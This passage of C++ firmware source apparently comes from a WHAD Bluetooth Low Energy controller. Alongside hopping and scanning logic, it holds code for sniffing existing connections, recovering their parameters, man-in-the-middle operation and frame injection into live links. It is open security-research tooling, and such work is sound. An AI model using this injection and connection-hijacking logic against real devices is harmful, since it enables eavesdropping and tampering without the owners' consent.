#include "blecontroller.h"
#include "../core.h"
#include <whad.h>

/**
 * Divide round helper.
 **/
#define DIVIDE_ROUND(N, D) ((N) + (D)/2) / (D)

/**
 * Channel Selection Algorithm #2 PRNG primitives.
 **/

uint16_t mam(uint16_t a, uint16_t b)
{
  return (17 * a + b) % (0x10000);
}

uint16_t permute(uint16_t v)
{
  v = (((v & 0xaaaa) >> 1) | ((v & 0x5555) << 1));
  v = (((v & 0xcccc) >> 2) | ((v & 0x3333) << 2));
  return (((v & 0xf0f0) >> 4) | ((v & 0x0f0f) << 4));
}

uint16_t prne(uint16_t counter, uint16_t chanid) {
  uint16_t prne;

  prne = counter ^ chanid;
  prne = mam(permute(prne), chanid);
  prne = mam(permute(prne), chanid);
  prne = mam(permute(prne), chanid);
  return prne ^ chanid;
}

uint16_t unmapped_event_channel_selection(uint16_t counter, uint16_t chanid)
{
  return prne(counter, chanid)%37;
}

/**
 * BLE controller impl.
 **/

int BLEController::channelToFrequency(int channel) {
	int freq = 0;
	if (channel == 37) freq = 2;
	else if (channel == 38) freq = 26;
	else if (channel == 39) freq = 80;
	else if (channel < 11) freq = 2*(channel+2);
	else freq = 2*(channel+3);
	return freq;
}

BLEController::BLEController(Radio *radio) : Controller(radio) {
	this->timerModule = Core::instance->getTimerModule();
	this->sequenceModule = Core::instance->getSequenceModule();
	this->sequenceModule->reset();
	this->connectionTimer = NULL;
	this->injectionTimer = NULL;
	this->masterTimer = NULL;
	this->discoveryTimer = NULL;
	this->initTimer = NULL;
	this->timeoutTimer = NULL;
	this->scanningTimer = NULL;
	this->advertisingTimer = NULL;

	this->remappingTable = NULL;

	this->scanningInterval = 1250 * 0x10;
	this->controllerState = IDLE;
	this->advertisementsTransmitIndicator = true;
	this->softwareFilterEnabled = false;

    /* Set legacy channel selection algorithm. */
    this->csa = CSA1;
    this->csa2_chan_id = 0;

	// Configure arbitrary BD address for now
	uint8_t oaddr[] = {0x11,	0x22, 0x33, 0x44,	0x55, 0x66};
	this->setOwnAddress(oaddr, true);

    /* No advertising PDU. */
    this->pending_txpdu = NULL;
    this->pending_txpdu_length = 0;

    /* No retransmission (yet). */
    this->centralRetransmission = false;
}

bool BLEController::deleteSequence(uint8_t id) {
	for (int i=0;i<MAX_SEQUENCES;i++) {
		if (
			this->sequenceModule->sequences[i] != NULL &&
			this->sequenceModule->sequences[i]->getIdentifier() == id
		) {
			this->sequenceModule->deleteSequence(this->sequenceModule->sequences[i]);
			return true;
		}
	}
	return false;
}

bool BLEController::checkManualTriggers(uint8_t id) {
	for (int i=0;i<MAX_SEQUENCES;i++) {
		if (
				this->sequenceModule->sequences[i] != NULL &&
				this->sequenceModule->sequences[i]->isReady() &&
				!(this->sequenceModule->sequences[i]->isTriggered()) &&
				this->sequenceModule->sequences[i]->getTrigger()->getType() == MANUAL_TRIGGER &&
				this->sequenceModule->sequences[i]->getIdentifier() == id
			) {
				ManualTrigger* trigger = (ManualTrigger*)this->sequenceModule->sequences[i]->getTrigger();
				trigger->trigger();
				this->sendTriggeredReport(this->sequenceModule->sequences[i]->getIdentifier());
				return true;
		}
	}
	return false;
}

void BLEController::checkSequenceReceptionTriggers(uint8_t *packet, size_t size) {
	for (int i=0;i<MAX_SEQUENCES;i++) {
		if (
				this->sequenceModule->sequences[i] != NULL &&
				this->sequenceModule->sequences[i]->isReady() &&
				!(this->sequenceModule->sequences[i]->isTriggered()) &&
				this->sequenceModule->sequences[i]->getTrigger()->getType() == RECEPTION_TRIGGER
			) {
				ReceptionTrigger* trigger = (ReceptionTrigger*)this->sequenceModule->sequences[i]->getTrigger();
				if (trigger->evaluate(packet, size)) {
					trigger->trigger();
					this->sendTriggeredReport(this->sequenceModule->sequences[i]->getIdentifier());
				}
		}
	}
}
void BLEController::checkSequenceConnectionEventTriggers(uint16_t connectionEvent) {
	for (int i=0;i<MAX_SEQUENCES;i++) {
		if (
				this->sequenceModule->sequences[i] != NULL &&
				this->sequenceModule->sequences[i]->isReady() &&
				!(this->sequenceModule->sequences[i]->isTriggered()) &&
				this->sequenceModule->sequences[i]->getTrigger()->getType() == CONNECTION_EVENT_TRIGGER
			) {
				ConnectionEventTrigger* trigger = (ConnectionEventTrigger*)this->sequenceModule->sequences[i]->getTrigger();
				if (trigger->evaluate(connectionEvent)) {
					trigger->trigger();
					this->sendTriggeredReport(this->sequenceModule->sequences[i]->getIdentifier());
				}
		}
	}
}

void BLEController::executeSequences() {
	for (int i=0;i<MAX_SEQUENCES;i++) {
		if (
				this->sequenceModule->sequences[i] != NULL &&
				this->sequenceModule->sequences[i]->isReady() &&
				this->sequenceModule->sequences[i]->isTriggered()
			) {
				if (!(this->sequenceModule->sequences[i]->isTerminated())) {
					if (
						this->sequenceModule->sequences[i]->getDirection() == BLE_TO_SLAVE &&
						(this->controllerState == SIMULATING_MASTER || this->controllerState == PERFORMING_MITM)
					) {

						uint8_t *packet;
						size_t packetSize;
						bool updateHeader; // ignored for now
						this->sequenceModule->sequences[i]->processPacket(&packet, &packetSize, &updateHeader);
						this->setMasterPayload(packet, packetSize);
						free(packet);
					}
					else if (
						this->sequenceModule->sequences[i]->getDirection() == BLE_TO_MASTER &&
						(this->controllerState == SIMULATING_SLAVE || this->controllerState == PERFORMING_MITM)
					) {
						uint8_t *packet;
						size_t packetSize;
						bool updateHeader;
						this->sequenceModule->sequences[i]->processPacket(&packet, &packetSize, &updateHeader);
						this->setSlavePayload(packet, packetSize);
						free(packet);
					}
					else if (
						this->sequenceModule->sequences[i]->getDirection() == BLE_TO_MASTER &&
						this->controllerState == SNIFFING_CONNECTION
					) {
						uint8_t *packet;
						size_t packetSize;
						bool updateHeader;
						this->sequenceModule->sequences[i]->processPacket(&packet, &packetSize, &updateHeader);
						this->setAttackPayload(packet, packetSize);
						this->startAttack(BLE_ATTACK_FRAME_INJECTION_TO_MASTER);
						free(packet);
					}
					else if (
						this->sequenceModule->sequences[i]->getDirection() == BLE_TO_SLAVE &&
						this->controllerState == SNIFFING_CONNECTION
					) {
						uint8_t *packet;
						size_t packetSize;
						bool updateHeader;
						this->sequenceModule->sequences[i]->processPacket(&packet, &packetSize, &updateHeader);
						this->setAttackPayload(packet, packetSize);
						free(packet);
						this->startAttack(BLE_ATTACK_FRAME_INJECTION_TO_SLAVE);
					}

				}
				else {
					this->sequenceModule->deleteSequence(this->sequenceModule->sequences[i]);
				}

			}
	}
}
void BLEController::setOwnAddress(uint8_t *address, bool random) {
	this->own.bytes[0] = address[5];
	this->own.bytes[1] = address[4];
	this->own.bytes[2] = address[3];
	this->own.bytes[3] = address[2];
	this->own.bytes[4] = address[1];
	this->own.bytes[5] = address[0];
	this->ownRandom = random;
}

bool BLEController::configureEncryption(uint8_t *key, uint8_t *iv, uint32_t counter) {
	for (int i=0;i<16;i++) this->encryptionData.key[i] = key[i];
	for (int i=0;i<8;i++) this->encryptionData.iv[i] = iv[7-i]; //memcpy(this->encryptionData.iv, iv, 8);
	this->encryptionData.direction = 0;
	return true;
}

bool BLEController::startEncryption() {
	this->radio->enableEncryption((uint32_t)&(this->encryptionData));
	return true;
}

bool BLEController::stopEncryption() {
	bsp_board_led_off(0);
	bsp_board_led_off(1);
	this->radio->disableEncryption();
	return true;
}


void BLEController::onMatch(uint8_t *buffer, size_t size) {
	if ((buffer[0] & 3) == 2 && (buffer[1]) == 7) // && buffer[6] == 0xa)
		return;
}

void BLEController::setFollowMode(bool follow) {
	this->follow = follow;
}

void BLEController::setEmptyTransmitIndicator(bool emptyTransmitIndicator) {
	this->emptyTransmitIndicator = emptyTransmitIndicator;
}

void BLEController::setAdvertisementsTransmitIndicator(bool advertisementsTransmitIndicator) {
	this->advertisementsTransmitIndicator = advertisementsTransmitIndicator;
}


int BLEController::getChannel() {
	return this->channel;
}

void BLEController::setChannel(int channel) {
	if (channel == 37 || channel == 38 || channel == 39) this->lastAdvertisingChannel = channel;
	this->channel = channel;
	/*
	if (this->controllerState == REACTIVE_JAMMING) {
		uint8_t whitened_pattern[this->reactiveJammingPattern.size];
		for (size_t i=0;i<this->reactiveJammingPattern.size;i++) {
			whitened_pattern[this->reactiveJammingPattern.size - 1 - i] = dewhiten_byte_ble(this->reactiveJammingPattern.pattern[i], this->reactiveJammingPattern.position+i, this->channel);
		}
	}
	else {
		Core::instance->getLinkModule()->sendSignalToSlave(this->channel);
	}*/
	this->radio->fastFrequencyChange(BLEController::channelToFrequency(channel),channel);
}

void BLEController::setAnchorPoint(uint32_t timestamp) {
		this->lastAnchorPoint = timestamp;
		this->connectionTimer->update(this->hopInterval*1250UL-350, timestamp);
		if (!this->connectionTimer->isStarted()) this->connectionTimer->start();

		if (this->injectionTimer != NULL && this->attackStatus.running && !this->attackStatus.successful) {
			int window = (int)(((double)(this->masterSCA+this->slaveSCA) / 1000000.0) * (this->hopInterval * 1250)) + 16;
			this->injectionTimer->update(this->hopInterval*1250UL - window, timestamp);
			if (!this->injectionTimer->isStarted()) {
				this->injectionTimer->start();
			}
	}
	if (this->masterTimer != NULL && (this->controllerState == SYNCHRONIZING_MASTER || this->controllerState == SYNCHRONIZING_MITM || this->controllerState == PERFORMING_MITM) ) {
		this->masterTimer->update(5*1250UL, timestamp);
		if (!this->masterTimer->isStarted()) this->masterTimer->start();
	}

	if (this->masterTimer != NULL && this->controllerState == SIMULATING_MASTER) {
		this->masterTimer->update(this->hopInterval*1250UL, timestamp);
		if (!this->masterTimer->isStarted()) this->masterTimer->start();
	}

}

void BLEController::updateHopInterval(uint16_t hopInterval) {
	// This method update the hop interval in use
	this->hopInterval = hopInterval;
}

void BLEController::updateHopIncrement(uint8_t hopIncrement) {
	// This method update the hop increment in use
	this->hopIncrement = hopIncrement;
}

void BLEController::setMonitoredChannels(uint8_t *channels) {
	this->activeConnectionRecovery.monitoredChannelsCount = 0;
	for (int i=0; i<5; i++) {
		for (int j=0; j<8; j++) {
			if ((8*i + j) < 37) {
				if (channels[i] & (1<<j)) {
					this->activeConnectionRecovery.monitoredChannels[8*i + j] = true;
					this->activeConnectionRecovery.monitoredChannelsCount++;
				}
				else {
					this->activeConnectionRecovery.monitoredChannels[8*i + j] = false;
				}
			}
		}
	}
}

void BLEController::updateChannelsInUse(uint8_t* channelMap) {
	memcpy(this->channelMap, channelMap, 5);
	// This method extracts the channels in use from the channel map and build the remapping Table
	this->numUsedChannels = 0;
	for (int i=0; i<5; i++) {
		for (int j=0; j<8; j++) {
			if ((8*i + j) < 37) {
				if (channelMap[i] & (1<<j)) {
					this->channelsInUse[8*i + j] = true;
					this->numUsedChannels++;
				}
				else {
					this->channelsInUse[8*i + j] = false;
				}
			}
		}
	}
	if (this->remappingTable != NULL) free(this->remappingTable);
	this->remappingTable = (int*)malloc(sizeof(int)* this->numUsedChannels);
	int j=0;
	for (int i=0;i<37;i++) {;
		if (this->channelsInUse[i]) {
			this->remappingTable[j] = i;
			j++;
		}
	}
}

void BLEController::generateLegacyHoppingSequence(uint8_t hopIncrement, uint8_t *sequence) {
	uint8_t channel = 0;
	for (int i=0;i<37;i++) {
		if (this->channelsInUse[channel]) {
			sequence[i] = channel;
		}
		else {
			sequence[i] = this->remappingTable[channel % this->numUsedChannels];
		}
		channel = (channel + hopIncrement) % 37;
	}
}

void BLEController::generateAllHoppingSequences() {
		for (uint8_t hopIncrement=0;hopIncrement<12;hopIncrement++) {
			this->activeConnectionRecovery.hoppingSequences[hopIncrement] = (uint8_t*)malloc(sizeof(uint8_t) * 37);
			this->generateLegacyHoppingSequence(hopIncrement+5, this->activeConnectionRecovery.hoppingSequences[hopIncrement]);
		}
}
int BLEController::findChannelIndexInHoppingSequence(uint8_t hopIncrement, uint8_t channel, uint8_t start) {
		for (int i=0; i<37; i++) {
			if (this->activeConnectionRecovery.hoppingSequences[hopIncrement][(start + i) % 37] == channel) {
				return (start + i) % 37;
			}
		}
		return -1;
}

int BLEController::computeDistanceBetweenChannels(uint8_t hopIncrement, uint8_t firstChannel, uint8_t secondChannel) {
		int firstIndex = this->findChannelIndexInHoppingSequence(hopIncrement, firstChannel, 0);
		int secondIndex = this->findChannelIndexInHoppingSequence(hopIncrement, secondChannel, firstIndex);
		return (secondIndex > firstIndex ? (secondIndex - firstIndex) : (secondIndex - firstIndex + 37));
}

void BLEController::generateLegacyHoppingLookUpTables(uint8_t firstChannel, uint8_t secondChannel) {
		for (int i=0;i<12;i++) {
			this->activeConnectionRecovery.lookUpTables[i] = this->computeDistanceBetweenChannels(i, firstChannel, secondChannel);
		}
}

void BLEController::findUniqueChannels(uint8_t *firstChannel, uint8_t* secondChannel) {
	for (uint8_t channel=0; channel<37;channel++) {
		if (this->channelsInUse[channel]) {
			// Check if channel is unique across all possible sequences
			int j=0;
			int count=0;
			for (uint8_t hopIncrement=0; hopIncrement<12;hopIncrement++) {
				count = 0;
				for (uint8_t i=0; i<37; i++) {
					if (this->activeConnectionRecovery.hoppingSequences[hopIncrement][i] == channel) {
						count += 1;
						if (count > 1) break;
					}
				}
				if (count > 1) j = 1;
			}
			// First channel is unique, let's find another one
			if (j==0) {
					*firstChannel = channel;

					for (j=0;j<37;j++) {
						if (this->channelsInUse[j]) {
							this->generateLegacyHoppingLookUpTables(*firstChannel, j);
							bool duplicates = false;
							for (uint8_t i=0;i<11;i++) {
								for (uint8_t k=i+1;k<12;k++) {
									if (this->activeConnectionRecovery.lookUpTables[i] == this->activeConnectionRecovery.lookUpTables[k]) {
										duplicates = true;
									}
								}
							}
							if (!duplicates) {
								*secondChannel = j;
								for (uint8_t i=0;i<37;i++) {
										this->activeConnectionRecovery.reverseLookUpTables[i] = 0;
								}
								for (uint8_t i=0;i<12;i++) {
									this->activeConnectionRecovery.reverseLookUpTables[this->activeConnectionRecovery.lookUpTables[i]] = (i + 5);
								}
							}
						}
					}
			}
		}
	}
}


int BLEController::nextChannel() {
    switch (this->csa) {

        case CSA2:
            {
                // Compute next unmapped channel.
                this->unmappedChannel = unmapped_event_channel_selection(this->connectionEventCount, this->csa2_chan_id);
                this->lastUnmappedChannel = this->unmappedChannel;

                // Remap channel if required.
                if (this->channelsInUse[this->unmappedChannel]) {
                    return this->unmappedChannel;
                } else {
                    // Remapping following Vol 6, Part B, Section 4.5.8.3.4
                    uint32_t remappingIndex = ((uint32_t)this->numUsedChannels * (uint32_t)prne(this->connectionEventCount, this->csa2_chan_id))/0x10000;
                    return this->remappingTable[remappingIndex];
                }
            }
            break;

        default:
        case CSA1:
            {
                // This method calculates the next channel using Channel Selection Algorithm #1
                this->unmappedChannel = (this->lastUnmappedChannel + this->hopIncrement) % 37;
                this->lastUnmappedChannel = this->unmappedChannel;
                if (this->channelsInUse[this->unmappedChannel]) {
                    return this->unmappedChannel;
                }
                else {
                    int remappingIndex = this->unmappedChannel % this->numUsedChannels;
                    return this->remappingTable[remappingIndex];
                }
            }
            break;
    }
}

void BLEController::clearConnectionUpdate() {
	this->connectionUpdate.type = UPDATE_TYPE_NONE;
	this->connectionUpdate.instant = 0;
	this->connectionUpdate.hopInterval = 0;
	this->connectionUpdate.windowSize = 0;
	this->connectionUpdate.windowOffset = 0;
	this->connectionUpdate.channelMap[0] = 0;
	this->connectionUpdate.channelMap[1] = 0;
	this->connectionUpdate.channelMap[2] = 0;
	this->connectionUpdate.channelMap[3] = 0;
	this->connectionUpdate.channelMap[4] = 0;
}

void BLEController::prepareConnectionUpdate(uint16_t instant, uint16_t hopInterval, uint8_t windowSize, uint8_t windowOffset,uint16_t latency) {
	this->connectionUpdate.type = UPDATE_TYPE_CONNECTION_UPDATE_REQUEST;
	this->connectionUpdate.instant = instant;
	this->connectionUpdate.hopInterval = hopInterval;
	this->connectionUpdate.windowSize = windowSize;
	this->connectionUpdate.windowOffset = windowOffset;
	this->connectionUpdate.channelMap[0] = 0;
	this->connectionUpdate.channelMap[1] = 0;
	this->connectionUpdate.channelMap[2] = 0;
	this->connectionUpdate.channelMap[3] = 0;
	this->connectionUpdate.channelMap[4] = 0;
	this->latency = latency;
}

void BLEController::prepareConnectionUpdate(uint16_t instant, uint8_t *channelMap) {
	this->connectionUpdate.type = UPDATE_TYPE_CHANNEL_MAP_REQUEST;
	this->connectionUpdate.instant = instant;
	this->connectionUpdate.hopInterval = 0;
	this->connectionUpdate.windowSize = 0;
	this->connectionUpdate.windowOffset = 0;
	for (int i=0;i<5;i++) this->connectionUpdate.channelMap[i] = channelMap[i];

}

void BLEController::clearPhyUpdate(void) {
    this->phyUpdate.type = PHY_UPDATE_NONE;
    this->phyUpdate.c2p = 0;
    this->phyUpdate.p2c = 0;
    this->phyUpdate.instant = 0;
}

void BLEController::applyPhyUpdate(void) {
	if (this->phyUpdate.type != PHY_UPDATE_NONE && this->connectionEventCount == this->phyUpdate.instant) {
        /* Update PHY. */
        switch (this->phyUpdate.c2p) {
            // BLE 1M
            case 1:
                {
                    if (this->radio->getPhy() != BLE_1MBITS) {
                        /* Update PHY in radio. */
                        this->radio->setPhy(BLE_1MBITS);
                    }
                }
                break;

            // BLE 2M
            case 2:
                {
                    if (this->radio->getPhy() != BLE_2MBITS) {
                        /* Update PHY in radio. */
                        this->radio->setPhy(BLE_2MBITS);
                    }
                }
                break;

            default:
                break;
        }

        // Clear PHY update.
        this->clearPhyUpdate();
	}
}

void BLEController::preparePhyUpdate(uint16_t instant, uint8_t c2p, uint8_t p2c) {
    this->phyUpdate.type = PHY_UPDATE_BOTH;
    this->phyUpdate.c2p = c2p;
    this->phyUpdate.p2c = p2c;
    this->phyUpdate.instant = instant;
}

void BLEController::updateMasterSequenceNumbers(uint8_t sn, uint8_t nesn) {
	this->masterSequenceNumbers.sn = sn;
	this->masterSequenceNumbers.nesn = nesn;
}

void BLEController::updateSlaveSequenceNumbers(uint8_t sn, uint8_t nesn) {
	this->slaveSequenceNumbers.sn = sn;
	this->slaveSequenceNumbers.nesn = nesn;
}

void BLEController::updateSimulatedMasterSequenceNumbers(uint8_t sn, uint8_t nesn) {
	this->simulatedMasterSequenceNumbers.sn = sn;
	this->simulatedMasterSequenceNumbers.nesn = nesn;
}

void BLEController::updateSimulatedSlaveSequenceNumbers(uint8_t sn, uint8_t nesn) {
	this->simulatedSlaveSequenceNumbers.sn = sn;
	this->simulatedSlaveSequenceNumbers.nesn = nesn;
}
void BLEController::updateInjectedSequenceNumbers(uint8_t sn, uint8_t nesn) {
	this->attackStatus.injectedSequenceNumbers.sn = sn;
	this->attackStatus.injectedSequenceNumbers.nesn = nesn;
}

void BLEController::applyConnectionUpdate() {
	if (this->connectionUpdate.type != UPDATE_TYPE_NONE && this->connectionEventCount == this->connectionUpdate.instant) {
		if (this->connectionUpdate.type == UPDATE_TYPE_CONNECTION_UPDATE_REQUEST) {
			this->updateHopInterval(this->connectionUpdate.hopInterval);
			this->setAnchorPoint(this->lastAnchorPoint);
			this->sync = false;
		}
		else if (this->connectionUpdate.type == UPDATE_TYPE_CHANNEL_MAP_REQUEST) {
			this->updateChannelsInUse(this->connectionUpdate.channelMap);
		}
		this->clearConnectionUpdate();
	}
}
void BLEController::setAttackPayload(uint8_t *payload, size_t size) {
	for (size_t i=0;i<size;i++) {
		this->attackStatus.payload[i] = payload[i];
	}
	this->attackStatus.size = size;
}

void BLEController::setSlavePayload(uint8_t *payload, size_t size) {
	for (size_t i=0;i<size;i++) {
		this->slavePayload.payload[i] = payload[i];
	}
	this->slavePayload.size = size;
    this->slavePayload.loaded = false;
	this->slavePayload.transmitted = false;
	this->slavePayload.responseReceived = false;
	this->slavePayload.lastTransmitInstant = 0;
}

void BLEController::setMasterPayload(uint8_t *payload, size_t size) {
	for (size_t i=0;i<size;i++) {
		this->masterPayload.payload[i] = payload[i];
	}
	this->masterPayload.size = size;
	this->masterPayload.transmitted = false;
	this->masterPayload.responseReceived = false;
	this->masterPayload.lastTransmitInstant = 0;
}

bool BLEController::stopConnection() {
	// Stop the timers
	this->releaseTimers();


	// We are not synchronized anymore
	this->sync = false;
	// We are not waiting for an update
	this->clearConnectionUpdate();
	this->clearPhyUpdate();
    // If we were simulating slave, exit slave mode
	if (this->controllerState == SIMULATING_SLAVE || this->controllerState == PERFORMING_MITM || this->controllerState == CONNECTION_INITIATION_SLAVE) this->exitSlaveMode();
	this->masterPayload.transmitted = true;
    this->masterPayload.loaded = false;
	this->slavePayload.transmitted = true;
    this->slavePayload.loaded = false;
	// Reconfigure radio to receive advertisements
	this->setHardwareConfiguration(0x8e89bed6,0x555555);

	// Reset the channel
	this->setChannel(this->lastAdvertisingChannel);

	this->controllerState = SNIFFING_ADVERTISEMENTS;

	//Core::instance->getLedModule()->off(LED2);
	return false;
}

bool BLEController::connectionLost() {
	//We are sending a notification to Host
	bsp_board_led_off(0);

	this->sendConnectionReport(DISCONNECTED);
	this->sendConnectionReport(CONNECTION_LOST);
	return this->stopConnection();
}

bool BLEController::goToNextChannel() {

	if (this->controllerState != SNIFFING_ADVERTISEMENTS && this->controllerState != SCANNING) {
		// If we have not observed at least one packet, increase desyncCounter by one, otherwise resets this counter
		this->desyncCounter = (this->packetCount == 0 ? this->desyncCounter + 1 : 0);

		if (this->controllerState != SIMULATING_MASTER && this->desyncCounter == 1) {

            switch (this->connectionUpdate.type) {

                // if we observed a channel map request, let's consider it has been applied and our counter was wrong
                case UPDATE_TYPE_CHANNEL_MAP_REQUEST:
                    {
                        this->connectionEventCount = this->connectionUpdate.instant;
                        this->updateChannelsInUse(this->connectionUpdate.channelMap);
                        this->clearConnectionUpdate();
                        int channel = this->nextChannel();
                        this->setChannel(channel);
                    }
                    break;



                /**
                 * If we missed a PDU and we had a pending connection update request, chances
                 * are high that the new parameters have been set. Therefore, current event
                 * counter should be set to the instant of this pending connection update
                 * and the connection interval updated as soon as possible. We also need
                 * to take into account that we may have waited too long (at least a complete
                 * connection event) and that multiple connection events may have happen
                 * since (especially if the new interval value is very small).
                 **/
                case UPDATE_TYPE_CONNECTION_UPDATE_REQUEST:
                    {
                        if (this->controllerState == SNIFFING_CONNECTION && this->csa == CSA1) {
                            /* Compute old and new hop interval in microseconds. */
                            uint32_t now = this->connectionTimer->getLastTimestamp();
                            uint32_t oldInterval = this->hopInterval * 1250UL;
                            uint32_t newInterval = this->connectionUpdate.hopInterval * 1250UL;

                            /*
                             * In SNIFFING_CONNECTION, connection parameters may have been recovered from an
                             * existing connection, so our local connectionEventCount is not guaranteed to be
                             * aligned with the real LL instant.  A missed packet with a pending connection
                             * update is therefore handled from elapsed time and channel-sequence phase only.
                             *
                             * desyncCounter == 1 means the previous timer tick already moved us one channel
                             * after the last packet we received.  lastAnchorPoint now points to that missed
                             * old-interval anchor, so recover the last received anchor by going back one old
                             * interval.
                             */
                            uint32_t lastReceivedAnchor = this->lastAnchorPoint;
                            if (oldInterval > 0 && this->lastAnchorPoint >= oldInterval) {
                                lastReceivedAnchor -= oldInterval;
                            }

                            /*
                             * Target the next new-interval connection event after now.  If it is too close,
                             * skip events until the radio has enough time to retune before the expected PDU.
                             */
                            uint32_t elapsed = now - lastReceivedAnchor;
                            uint32_t targetEventsElapsed = (elapsed / newInterval) + 1;
                            uint32_t targetAnchor = lastReceivedAnchor + targetEventsElapsed * newInterval;
                            const uint32_t radioReconfigurationMargin = 150;

                            while ((uint32_t)(targetAnchor - now) <= radioReconfigurationMargin) {
                                targetEventsElapsed++;
                                targetAnchor += newInterval;
                            }

                            /*
                             * The local channel sequence is already one step after the last received packet.
                             * Advance only the missing delta so that the selected channel matches the chosen
                             * future event.
                             */
                            uint32_t additionalSteps = (targetEventsElapsed > 1 ? targetEventsElapsed - 1 : 0);
                            uint16_t updateInstant = this->connectionUpdate.instant;

                            /* Update connection hop interval with the connection update value. */
                            this->updateHopInterval(this->connectionUpdate.hopInterval);

                            /* Pending connection update has been processed, clear it. */
                            this->clearConnectionUpdate();

                            /*
                             * Skip missed channels to reach the next expected channel based on the current channel
                             * map and hop increment.
                             */

                            if (additionalSteps > 0) {
                                int channel = this->channel;

                                for (uint32_t i=0; i < additionalSteps; i++) {
                                    channel = this->nextChannel();
                                }
                                this->setChannel(channel);
                            }

                            /*
                             * Re-anchor the event counter to the LL instant and the number of events elapsed
                             * with the new interval.  CSA1 does not need an absolute counter for hopping, but
                             * keeping it close to the real timeline avoids destabilizing trigger/update logic.
                             */
                            this->connectionEventCount = updateInstant + targetEventsElapsed;
                            this->connectionTimer->update(this->hopInterval*1250UL, now);

                            /*
                             * We selected a future event to catch.  Schedule the following timer from that
                             * future anchor and wait for the radio to receive/re-anchor on the selected event.
                             */
                            this->lastPacketCount = this->packetCount;
                            this->packetCount = 0;
                            this->sync = false;
                            return true;
                        }
                    }
                    break;

                default:
                case UPDATE_TYPE_NONE:
                    break;
            }
        }

		// If the desyncCounter is greater than three, the connection is considered lost
		if (this->desyncCounter > 5 && !this->attackStatus.running) {
            return this->connectionLost();
		}
		// If we are still following the connection
		else {

            uint32_t now = this->connectionTimer->getLastTimestamp();
			this->connectionTimer->update(this->hopInterval*1250UL, now);

            // If connection timer is set as single shot, we are waiting for our first
            // packet. Timer should be changed to repeated and started again.
			if (this->connectionTimer->getMode() == SINGLE_SHOT) {
                this->connectionTimer->setMode(REPEATED);
                this->connectionTimer->start();
            }
            
            // Compute and update lastAnchorPoint.
			this->lastAnchorPoint = this->lastAnchorPoint + this->hopInterval*1250UL;
			this->checkAttackSuccess();
			this->lastPacketCount = this->packetCount;
			this->packetCount = 0;
			this->connectionEventCount++;

			// Check if we have a connection update and apply it if necessary
			this->applyConnectionUpdate();

            // Check if we have a PHY update and apply it if necessary.
            this->applyPhyUpdate();

			// Go to the next channel
			int channel = this->nextChannel();
			this->setChannel(channel);


			this->checkSequenceConnectionEventTriggers(this->connectionEventCount);
			this->executeSequences();

			this->executeAttack();
			//bsp_board_led_invert(0);

		}
		return this->desyncCounter <= 5;
	}
	else if (this->controllerState == SCANNING) {
		if (this->channel == 37) {
			this->setChannel(38);
		}
		else if (this->channel == 38) {
			this->setChannel(39);
		}
		else if (this->channel == 39) {
			this->setChannel(37);
		}
		else {
			this->setChannel(37);
		}
		return true;
	}
	return false;
}

void BLEController::setScanningInterval(uint32_t interval) {
	this->scanningInterval = interval;
}

void BLEController::start() {
	if (this->controllerState == CONNECTION_INITIATION) return;


	this->lastAdvertisingChannel = 37;
	this->follow = true;

	if (this->controllerState == ADVERTISING) {
		this->setHardwareConfiguration(0x8e89bed6,0x555555);
		this->newAdvertisingTransmission();
	}
	if (this->controllerState == SNIFFING_ADVERTISEMENTS) {

		this->setHardwareConfiguration(0x8e89bed6,0x555555);
	}
	else if (this->controllerState == SCANNING) {
		this->setChannel(37);
		this->setHardwareConfiguration(0x8e89bed6, 0x555555);

        /* Disable hardware address filtering. */
        this->setFilter(true, 0xFF, 0xFF, 0xFF, 0xFF, 0xFF, 0xFF, FilterMode::Disabled);

        /* Configure radio if active scanning is required. */
		if (this->activeScanning) {
            this->scanReqSent = false;
			this->radio->enableAutoTXafterRX();
			this->radio->setInterFrameSpacing(145);
			this->radio->setFastRampUpTime(false);
			this->radio->reload();
		}

		if (this->scanningTimer == NULL) {
			this->scanningTimer = this->timerModule->getTimer();
			this->scanningTimer->setMode(REPEATED);
			this->scanningTimer->setCallback((ControllerCallback)&BLEController::goToNextChannel, this);
			this->scanningTimer->update(1000000); /* 1s */
			this->scanningTimer->start();
		}
	}
	else if (this->controllerState == SNIFFING_ACCESS_ADDRESS) {
		this->activeConnectionRecovery.accessAddressPreamble = 0xAA;
		this->setAccessAddressDiscoveryConfiguration(0xAA);
		this->resetAccessAddressesCandidates();

		if (this->discoveryTimer == NULL) {
			this->discoveryTimer = this->timerModule->getTimer();
			this->discoveryTimer->setMode(REPEATED);
			this->discoveryTimer->setCallback((ControllerCallback)&BLEController::hopToNextDataChannel, this);
			this->discoveryTimer->update(4000000);
			if (!this->discoveryTimer->isStarted()) this->discoveryTimer->start();
		}
	}
	else if (this->controllerState == RECOVERING_CRC_INIT) {
		this->setCrcRecoveryConfiguration(this->accessAddress);

		if (this->discoveryTimer == NULL) {
			this->discoveryTimer = this->timerModule->getTimer();
			this->discoveryTimer->setMode(REPEATED);
			this->discoveryTimer->setCallback((ControllerCallback)&BLEController::hopToNextDataChannel, this);
			this->discoveryTimer->update(4000000);
			if (!this->discoveryTimer->isStarted()) this->discoveryTimer->start();
		}
	}
	else if (this->controllerState == RECOVERING_CHANNEL_MAP) {
		this->activeConnectionRecovery.validPacketOccurences = 0;
		this->setHardwareConfiguration(this->accessAddress, this->crcInit);
		if (this->discoveryTimer == NULL) {
			this->discoveryTimer = this->timerModule->getTimer();
			this->discoveryTimer->setMode(REPEATED);
			this->discoveryTimer->setCallback((ControllerCallback)&BLEController::hopToNextDataChannel, this);
			this->discoveryTimer->update(4000000);
			if (!this->discoveryTimer->isStarted()) this->discoveryTimer->start();
		}
	}

	else if (this->controllerState == RECOVERING_HOP_INTERVAL) {
		this->generateAllHoppingSequences();
		this->activeConnectionRecovery.validPacketOccurences = 0;

		this->activeConnectionRecovery.firstChannel = -1;
		this->activeConnectionRecovery.secondChannel = -1;

		this->findUniqueChannels(&(this->activeConnectionRecovery.firstChannel), &(this->activeConnectionRecovery.secondChannel));
		this->setChannel(this->activeConnectionRecovery.firstChannel);
		this->setHardwareConfiguration(this->accessAddress, this->crcInit);
		if (this->discoveryTimer != NULL) {
			this->discoveryTimer->stop();
			this->discoveryTimer->release();
			this->discoveryTimer = NULL;
		}
	}
	else if (this->controllerState == RECOVERING_HOP_INCREMENT) {

		//if (this->activeConnectionRecovery.firstChannel == -1 || this->activeConnectionRecovery.secondChannel == -1) {
			this->generateAllHoppingSequences();
			this->activeConnectionRecovery.validPacketOccurences = 0;
			this->findUniqueChannels(&(this->activeConnectionRecovery.firstChannel), &(this->activeConnectionRecovery.secondChannel));
